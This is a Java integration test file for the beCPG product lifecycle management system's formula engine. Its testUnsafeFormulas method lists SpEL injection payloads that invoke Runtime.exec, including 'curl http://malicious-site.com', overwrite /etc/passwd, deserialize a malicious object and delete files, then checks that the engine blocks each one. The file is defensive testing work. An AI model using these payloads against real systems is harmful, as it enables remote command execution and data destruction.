/*******************************************************************************
 * Copyright (C) 2010-2026 beCPG.
 *
 * This file is part of beCPG
 *
 * beCPG is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Lesser General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * beCPG is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Lesser General Public License for more details.
 *
 * You should have received a copy of the GNU Lesser General Public License along with beCPG. If not, see <http://www.gnu.org/licenses/>.
 ******************************************************************************/
package fr.becpg.test.repo.product.formulation;

import java.io.Serializable;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.Locale;

import org.alfresco.model.ContentModel;
import org.alfresco.repo.security.authentication.AuthenticationUtil;
import org.alfresco.service.cmr.dictionary.DictionaryService;
import org.alfresco.service.cmr.repository.NodeRef;
import org.alfresco.service.namespace.QName;
import org.apache.commons.logging.Log;
import org.apache.commons.logging.LogFactory;
import org.json.JSONArray;
import org.json.JSONObject;
import org.junit.Test;
import org.springframework.beans.factory.annotation.Autowired;

import fr.becpg.model.BeCPGModel;
import fr.becpg.model.PLMModel;
import fr.becpg.repo.formulation.FormulatedEntity;
import fr.becpg.repo.formulation.FormulationService;
import fr.becpg.repo.helper.AssociationService;
import fr.becpg.repo.helper.MLTextHelper;
import fr.becpg.repo.product.data.ClientData;
import fr.becpg.repo.product.data.FinishedProductData;
import fr.becpg.repo.product.data.SemiFinishedProductData;
import fr.becpg.repo.product.data.constraints.DeclarationType;
import fr.becpg.repo.product.data.constraints.ProductUnit;
import fr.becpg.repo.product.data.productList.CompoListDataItem;
import fr.becpg.repo.product.data.productList.CostListDataItem;
import fr.becpg.repo.product.data.productList.DynamicCharactListItem;
import fr.becpg.repo.product.data.productList.NutListDataItem;
import fr.becpg.repo.repository.AlfrescoRepository;
import fr.becpg.repo.repository.L2CacheSupport;
import fr.becpg.repo.repository.RepositoryEntity;
import fr.becpg.test.repo.product.AbstractFinishedProductTest;

/**
 *
 * @author matthieu
 *
 */
public class FormulaFormulationIT extends AbstractFinishedProductTest {

	protected static final Log logger = LogFactory.getLog(FormulaFormulationIT.class);

	@Autowired
	private AssociationService associationService;

	@Autowired
	private AlfrescoRepository<RepositoryEntity> alfrescoRepository;

	@Autowired
	private FormulationService<FormulatedEntity> formulationService;

	@Autowired
	@org.springframework.beans.factory.annotation.Qualifier("DictionaryService")
	protected DictionaryService dictionaryService;

	@Override
	public void setUp() throws Exception {
		super.setUp();
		// create RM and lSF
		initParts();
	}

	@Test
	public void testUnsafeFormulas() {

		List<String> unsafeFormulas = List.of(
				"T(fr.becpg.util.ApplicationContextHelper).getApplicationContext().getBean(\"scriptService\").executeScriptString(\"java.lang.Runtime\"+\".getRuntime()\" + \".ex\" + \"ec('ls')\", null, true);",
				"T(java.lang.Runtime).getRuntime().exec('curl http://malicious-site.com')",
				"T(java.nio.file.Files).write(java.nio.file.Paths.get('/etc/passwd'), 'malicious content'.getBytes())",
				"T(java.lang.Class).forName('java.lang.Runtime').getDeclaredMethod('getRuntime').setAccessible(true).invoke(null)",
				"T(java.io.ObjectInputStream).newInstance(new java.io.FileInputStream('/tmp/malicious_object.ser')).readObject()",
				"''.getClass().forName('java.lang.Runtime').getMethods()[6].invoke(''.getClass().forName('java.lang.Runtime')).exec('echo TEST')",
				"T(sun.misc.Unsafe).getUnsafe().allocateMemory(1024 * 1024 * 10)",
				"T(org.apache.commons.io.FileUtils).forceDelete(new java.io.File('/path/to/sensitive/file'))");

		for (String unsafeFormula : unsafeFormulas) {
			NodeRef finishedProductDataNodeRef = inWriteTx(() -> {
				FinishedProductData finishedProductData = new FinishedProductData();
				finishedProductData.setName("test FP " + unsafeFormula.hashCode());
				List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
				dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("formula").withFormula(unsafeFormula));
				finishedProductData.getCompoListView().setDynamicCharactList(dynamicCharactListItems);
				alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData);
				return finishedProductData.getNodeRef();
			});

			inWriteTx(() -> {
				L2CacheSupport.doInCacheContext(
						() -> AuthenticationUtil
								.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
						false, true);
				return true;
			});

			inReadTx(() -> {
				FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
				DynamicCharactListItem dynamicCharactListItem = finishedProductData.getCompoListView().getDynamicCharactList().get(0);
				assertTrue(dynamicCharactListItem.getErrorLog() != null && (dynamicCharactListItem.getErrorLog().toString().contains("Type is not authorized")
						|| dynamicCharactListItem.getErrorLog().toString().contains("Expression contains unsafe")));
				return null;
			});
		}
	}
	
	@Test
	public void testSafeFormula() {
		
		List<String> safeFormulas = List.of("@beCPG.join(\", \", {\" test \"})");
		
		for (String unsafeFormula : safeFormulas) {
			NodeRef finishedProductDataNodeRef = inWriteTx(() -> {
				FinishedProductData finishedProductData = new FinishedProductData();
				finishedProductData.setName("test FP " + unsafeFormula.hashCode());
				List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
				dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("formula").withFormula(unsafeFormula));
				finishedProductData.getCompoListView().setDynamicCharactList(dynamicCharactListItems);
				alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData);
				return finishedProductData.getNodeRef();
			});
			
			inWriteTx(() -> {
				L2CacheSupport.doInCacheContext(
						() -> AuthenticationUtil
						.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
						false, true);
				return true;
			});
			
			inReadTx(() -> {
				FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
				DynamicCharactListItem dynamicCharactListItem = finishedProductData.getCompoListView().getDynamicCharactList().get(0);
				assertTrue(dynamicCharactListItem.getErrorLog() == null);
				return null;
			});
		}
	}
	
	@Test
	public void testAuthorizedTypes() {

		NodeRef finishedProductDataNodeRef = inWriteTx(() -> {

			FinishedProductData finishedProductData = new FinishedProductData();
			finishedProductData.setName("testAuthorizedTypes FP");

			List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
			dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("formula").withFormula("T(fr.becpg.repo.product.data.RawMaterialData).toString();"));

			finishedProductData.getCompoListView().setDynamicCharactList(dynamicCharactListItems);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData);
			return finishedProductData.getNodeRef();
		});

		inWriteTx(() -> {
			L2CacheSupport.doInCacheContext(
					() -> AuthenticationUtil
							.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
					false, true);
			return true;
		});

		inReadTx(() -> {
			FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
			DynamicCharactListItem dynamicCharactListItem = finishedProductData.getCompoListView().getDynamicCharactList().get(0);
			assertEquals("class fr.becpg.repo.product.data.RawMaterialData", dynamicCharactListItem.getValue().toString());
			return null;
		});

		inWriteTx(() -> {
			FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
			List<DynamicCharactListItem> dynamicCharactList = finishedProductData.getCompoListView().getDynamicCharactList();
			dynamicCharactList.clear();
			dynamicCharactList.add(DynamicCharactListItem.build().withTitle("formula").withFormula("T(java.lang.System).toString();"));
			return alfrescoRepository.save(finishedProductData);
		});

		inWriteTx(() -> {
			L2CacheSupport.doInCacheContext(
					() -> AuthenticationUtil
							.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
					false, true);
			return true;
		});

		inReadTx(() -> {
			FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
			DynamicCharactListItem dynamicCharactListItem = finishedProductData.getCompoListView().getDynamicCharactList().get(0);
			assertTrue(dynamicCharactListItem.getErrorLog().toString().contains("Type is not authorized"));
			return null;
		});
	}

	@Test
	public void testVariantFiltersFormula() {

		NodeRef finishedProductDataNodeRef = inWriteTx(() -> {

			FinishedProductData finishedProductData = new FinishedProductData();
			finishedProductData.setName("testVariantFilters FP");

			List<CompoListDataItem> compoList = new ArrayList<>();
			compoList.add(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(rawMaterial1NodeRef));
			compoList.add(CompoListDataItem.build().withQtyUsed(2d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(rawMaterial2NodeRef));
			finishedProductData.getCompoListView().setCompoList(compoList);

			List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
			dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("qualifiedName").withFormula(
					"@beCPG.sum(getCompoList(new fr.becpg.repo.variant.filters.VariantFilters(true)),\"dataListItem.qty\")"));
			dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("alias")
					.withFormula("@beCPG.sum(getCompoList(new VariantFilters()),\"dataListItem.qty\")"));
			finishedProductData.getCompoListView().setDynamicCharactList(dynamicCharactListItems);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData);
			return finishedProductData.getNodeRef();
		});

		inWriteTx(() -> {
			L2CacheSupport.doInCacheContext(
					() -> AuthenticationUtil
							.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
					false, true);
			return true;
		});

		inReadTx(() -> {
			FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
			for (DynamicCharactListItem dynamicCharactListItem : finishedProductData.getCompoListView().getDynamicCharactList()) {
				assertNull(dynamicCharactListItem.getTitle(), dynamicCharactListItem.getErrorLog());
				assertEquals(3d, Double.parseDouble(dynamicCharactListItem.getValue().toString()), 0.001d);
			}
			return null;
		});
	}

	/**
	 * Checks that FormulationHelper is authorized by its exact class name, without opening the rest of its package.
	 */
	@Test
	public void testFormulationHelperFormula() {

		NodeRef finishedProductDataNodeRef = inWriteTx(() -> {

			FinishedProductData finishedProductData = new FinishedProductData();
			finishedProductData.setName("testFormulationHelper FP");

			List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
			dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("formulationHelper")
					.withFormula("T(fr.becpg.repo.product.formulation.FormulationHelper).getQtyWithLoss(2d, 50d)"));
			dynamicCharactListItems.add(DynamicCharactListItem.build().withTitle("samePackage")
					.withFormula("T(fr.becpg.repo.product.formulation.FormulaHelper).toString()"));
			finishedProductData.getCompoListView().setDynamicCharactList(dynamicCharactListItems);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData);
			return finishedProductData.getNodeRef();
		});

		inWriteTx(() -> {
			L2CacheSupport.doInCacheContext(
					() -> AuthenticationUtil
							.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
					false, true);
			return true;
		});

		inReadTx(() -> {
			FinishedProductData finishedProductData = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);
			DynamicCharactListItem formulationHelperItem = findDynamicCharact(finishedProductData, "formulationHelper");
			assertNull(formulationHelperItem.getErrorLog());
			assertEquals(3d, Double.parseDouble(formulationHelperItem.getValue().toString()), 0.001d);
			DynamicCharactListItem samePackageItem = findDynamicCharact(finishedProductData, "samePackage");
			assertTrue(samePackageItem.getErrorLog().toString().contains("Type is not authorized"));
			return null;
		});
	}

	private DynamicCharactListItem findDynamicCharact(FinishedProductData finishedProductData, String title) {
		for (DynamicCharactListItem dynamicCharactListItem : finishedProductData.getCompoListView().getDynamicCharactList()) {
			if (title.equals(dynamicCharactListItem.getTitle())) {
				return dynamicCharactListItem;
			}
		}
		throw new AssertionError("Dynamic characteristic not found: " + title);
	}

	@Test
	public void testCopyHelperFormula() {

		NodeRef finishedProductData1NodeRef = inWriteTx(() -> {

			ClientData client1 = new ClientData();
			client1.setName("Client 1");
			alfrescoRepository.create(getTestFolderNodeRef(), client1);

			FinishedProductData finishedProductData1 = new FinishedProductData();
			finishedProductData1.setName("Test Spel Formula 1");
			finishedProductData1.setLegalName("Test Spel Formula 1");

			List<CompoListDataItem> compoList = new ArrayList<>();
			compoList.add(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(localSF1NodeRef));
			compoList.add(CompoListDataItem.build().withParent(compoList.get(0)).withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Declare).withProduct(rawMaterial1NodeRef));
			finishedProductData1.getCompoListView().setCompoList(compoList);

			List<CostListDataItem> costList = new ArrayList<>();
			costList.add(new CostListDataItem(null, null, null, null, cost1, null));
			finishedProductData1.setCostList(costList);

			List<NutListDataItem> nutList = new ArrayList<>();
			nutList.add(NutListDataItem.build().withNut(nut1));
			finishedProductData1.setNutList(nutList);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData1);

			nodeService.createAssociation(finishedProductData1.getNodeRef(), supplier1, PLMModel.ASSOC_SUPPLIERS);
			nodeService.createAssociation(finishedProductData1.getNodeRef(), supplier2, PLMModel.ASSOC_SUPPLIERS);
			nodeService.createAssociation(finishedProductData1.getNodeRef(), client1.getNodeRef(), PLMModel.ASSOC_CLIENTS);

			return finishedProductData1.getNodeRef();

		});

		NodeRef finishedProductData2NodeRef = inWriteTx(() -> {

			FinishedProductData finishedProductData2 = new FinishedProductData();
			finishedProductData2.setName("Test Spel Formula 2");

			List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
			// Product
			dynamicCharactListItems.add(DynamicCharactListItem.build()
					.withTitle("Sync method")
					.withFormula("@beCPG.copy(@beCPG.findOne(\"" + finishedProductData1NodeRef
						+ "\"),{\"bcpg:suppliers\",\"bcpg:legalName\",\"bcpg:clients\" },{\"bcpg:costList\",\"bcpg:compoList\"})"));

			finishedProductData2.getCompoListView().setDynamicCharactList(dynamicCharactListItems);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData2);
			return finishedProductData2.getNodeRef();

		});

		NodeRef finishedProductData3NodeRef = inWriteTx(() -> {

			FinishedProductData finishedProductData2 = new FinishedProductData();
			finishedProductData2.setName("Test Spel Formula 3");

			List<DynamicCharactListItem> dynamicCharactListItems = new ArrayList<>();
			// Product
			dynamicCharactListItems.add(DynamicCharactListItem.build()
					.withTitle("Sync method")
					.withFormula("@beCPG.copy(@beCPG.findOne(\"" + finishedProductData1NodeRef
						+ "\"),{\"bcpg:suppliers\",\"bcpg:legalName\",\"bcpg:clients\" },{\"bcpg:costList\",\"bcpg:compoList|true\"})"));

			finishedProductData2.getCompoListView().setDynamicCharactList(dynamicCharactListItems);

			alfrescoRepository.create(getTestFolderNodeRef(), finishedProductData2);
			return finishedProductData2.getNodeRef();

		});

		inWriteTx(() -> {

			FinishedProductData finishedProductData2 = (FinishedProductData) alfrescoRepository.findOne(finishedProductData2NodeRef);
			FinishedProductData finishedProductData1 = (FinishedProductData) alfrescoRepository.findOne(finishedProductData1NodeRef);
			FinishedProductData finishedProductData3 = (FinishedProductData) alfrescoRepository.findOne(finishedProductData3NodeRef);

			assertEquals(2, finishedProductData1.getSuppliers().size());
			assertEquals("Client 1", finishedProductData1.getClients().get(0).getName());

			productService.formulate(finishedProductData2);

			productService.formulate(finishedProductData3);

			logger.debug(finishedProductData2.toString());

			assertEquals("Test Spel Formula 1", MLTextHelper.getClosestValue(finishedProductData2.getLegalName(), Locale.FRENCH));
			assertEquals(1, finishedProductData2.getCostList().size());
			assertEquals(2, finishedProductData2.getCompoList().size());
			assertEquals(1, finishedProductData2.getCompoListView().getDynamicCharactList().size());

			assertEquals(2, finishedProductData3.getCompoList().size());
			assertEquals(1, finishedProductData3.getCompoListView().getDynamicCharactList().size());

			assertEquals("Client 1", finishedProductData2.getClients().get(0).getName());
			assertEquals(2, finishedProductData2.getSuppliers().size());
			assertEquals(1, associationService.getTargetAssocs(finishedProductData2.getNodeRef(), PLMModel.ASSOC_CLIENTS).size());

			return finishedProductData2.getNodeRef();

		});

	}

	@Test
	public void testRecursiveFormula() {
		NodeRef finishedProductDataNodeRef = inWriteTx(() -> {

			SemiFinishedProductData sf2 = new SemiFinishedProductData();
			sf2.setName("SF2");
			NodeRef sf2NodeRef = alfrescoRepository.create(getTestFolderNodeRef(), sf2).getNodeRef();

			SemiFinishedProductData sf1 = new SemiFinishedProductData();
			sf1.setName("SF1");
			sf1.getCompoListView().setCompoList(Arrays.asList(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf2NodeRef)));
			NodeRef sf1NodeRef = alfrescoRepository.create(getTestFolderNodeRef(), sf1).getNodeRef();

			sf2.getCompoListView().setCompoList(Arrays.asList(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf1NodeRef)));
			alfrescoRepository.save(sf2);

			SemiFinishedProductData sf3 = new SemiFinishedProductData();
			sf3.setName("SF3");
			NodeRef sf3NodeRef = alfrescoRepository.create(getTestFolderNodeRef(), sf3).getNodeRef();

			SemiFinishedProductData sf4 = new SemiFinishedProductData();
			sf4.setName("SF4");
			NodeRef sf4NodeRef = alfrescoRepository.create(getTestFolderNodeRef(), sf4).getNodeRef();

			SemiFinishedProductData sf5 = new SemiFinishedProductData();
			sf5.setName("SF5");
			NodeRef sf5NodeRef = alfrescoRepository.create(getTestFolderNodeRef(), sf5).getNodeRef();

			sf4.getCompoListView().setCompoList(Arrays.asList(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf5NodeRef)));
			alfrescoRepository.save(sf4);

			List<CompoListDataItem> compoList = new ArrayList<>();
			compoList.add(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf4NodeRef));
			compoList.add(CompoListDataItem.build().withQtyUsed(5d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf4NodeRef));

			sf3.getCompoListView().setCompoList(compoList);
			alfrescoRepository.save(sf3);

			FinishedProductData fp1 = new FinishedProductData();
			fp1.setName("FP1");

			DynamicCharactListItem dynamicChar = DynamicCharactListItem.build().withTitle("formula").withFormula("90");
			dynamicChar.setMultiLevelFormula(true);
			dynamicChar.setColumnName("bcpg_dynamicCharactColumn1");

			fp1.getCompoListView().setDynamicCharactList(Arrays.asList(dynamicChar));

			List<CompoListDataItem> compoListFP = new ArrayList<>();
			compoListFP.add(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf1NodeRef));
			compoListFP.add(CompoListDataItem.build().withQtyUsed(1d).withUnit(ProductUnit.kg).withLossPerc(0d)
					.withDeclarationType(DeclarationType.Detail).withProduct(sf3NodeRef));
			fp1.getCompoListView().setCompoList(compoListFP);

			alfrescoRepository.create(getTestFolderNodeRef(), fp1);

			return fp1.getNodeRef();
		});

		inWriteTx(() -> {
			L2CacheSupport.doInCacheContext(
					() -> AuthenticationUtil
							.runAsSystem(() -> formulationService.formulate(finishedProductDataNodeRef, FormulationService.DEFAULT_CHAIN_ID)),
					false, true);
			return true;
		});

		inWriteTx(() -> {
			FinishedProductData fp1 = (FinishedProductData) alfrescoRepository.findOne(finishedProductDataNodeRef);

			int checks = 0;

			for (CompoListDataItem item : fp1.getCompoList()) {
				SemiFinishedProductData semiFinishedProduct = (SemiFinishedProductData) alfrescoRepository.findOne(item.getProduct());
				Serializable dynamicCol = nodeService.getProperty(item.getNodeRef(),
						QName.createQName(BeCPGModel.BECPG_URI, "dynamicCharactColumn1"));

				assertNotNull(dynamicCol);

				JSONObject json = new JSONObject(dynamicCol.toString());
				if ("SF1".equals(semiFinishedProduct.getName())) {
					assertEquals(3, ((JSONArray) json.get("sub")).length());
					checks++;
				} else if ("SF3".equals(semiFinishedProduct.getName())) {
					assertEquals(4, ((JSONArray) json.get("sub")).length());
					checks++;
				}
			}

			assertEquals(2, checks);
			return fp1.getNodeRef();
		});
	}

	@Test
	public void testDynamicColumnNameResolverSorting() {
		inWriteTx(() -> {
			NodeRef folder = nodeService.createNode(getTestFolderNodeRef(), ContentModel.ASSOC_CONTAINS,
					QName.createQName(BeCPGModel.BECPG_URI, "testFolder"), ContentModel.TYPE_FOLDER).getChildRef();

			// Create multiple dynamic column nodes on the same column name with different sort indices and titles
			java.util.Map<QName, java.io.Serializable> props1 = new java.util.HashMap<>();
			props1.put(PLMModel.PROP_DYNAMICCHARACT_COLUMN, "bcpg_dynamicCharactColumn1");
			props1.put(PLMModel.PROP_DYNAMICCHARACT_TITLE, "High Sort Title");
			props1.put(BeCPGModel.PROP_SORT, 20);
			props1.put(ContentModel.PROP_NAME, "dyn1");
			nodeService.createNode(folder, ContentModel.ASSOC_CONTAINS,
					QName.createQName(BeCPGModel.BECPG_URI, "dyn1"), PLMModel.TYPE_DYNAMICCHARACTLIST, props1);

			java.util.Map<QName, java.io.Serializable> props2 = new java.util.HashMap<>();
			props2.put(PLMModel.PROP_DYNAMICCHARACT_COLUMN, "bcpg_dynamicCharactColumn1");
			props2.put(PLMModel.PROP_DYNAMICCHARACT_TITLE, "Low Sort Title");
			props2.put(BeCPGModel.PROP_SORT, 10);
			props2.put(ContentModel.PROP_NAME, "dyn2");
			nodeService.createNode(folder, ContentModel.ASSOC_CONTAINS,
					QName.createQName(BeCPGModel.BECPG_URI, "dyn2"), PLMModel.TYPE_DYNAMICCHARACTLIST, props2);

			java.util.Map<QName, java.io.Serializable> props3 = new java.util.HashMap<>();
			props3.put(PLMModel.PROP_DYNAMICCHARACT_COLUMN, "bcpg_dynamicCharactColumn1");
			props3.put(PLMModel.PROP_DYNAMICCHARACT_TITLE, "Lowest Sort Title");
			props3.put(BeCPGModel.PROP_SORT, 5);
			props3.put(ContentModel.PROP_NAME, "dyn3");
			nodeService.createNode(folder, ContentModel.ASSOC_CONTAINS,
					QName.createQName(BeCPGModel.BECPG_URI, "dyn3"), PLMModel.TYPE_DYNAMICCHARACTLIST, props3);

			// Instantiate DynamicColumnNameResolver with filter
			fr.becpg.repo.entity.datalist.data.DataListFilter filter = new fr.becpg.repo.entity.datalist.data.DataListFilter();
			filter.setParentNodeRef(folder);

			fr.becpg.repo.form.column.decorator.DynamicColumnNameResolver resolver =
					new fr.becpg.repo.form.column.decorator.DynamicColumnNameResolver(filter, nodeService, dictionaryService);

			// The resolver must resolve "dynamicCharactColumn1" to "High Sort Title" (highest sort value)
			String resolvedTitle = resolver.getTitle(QName.createQName(BeCPGModel.BECPG_URI, "dynamicCharactColumn1"));
			assertEquals("High Sort Title", resolvedTitle);

			return null;
		});
	}

}
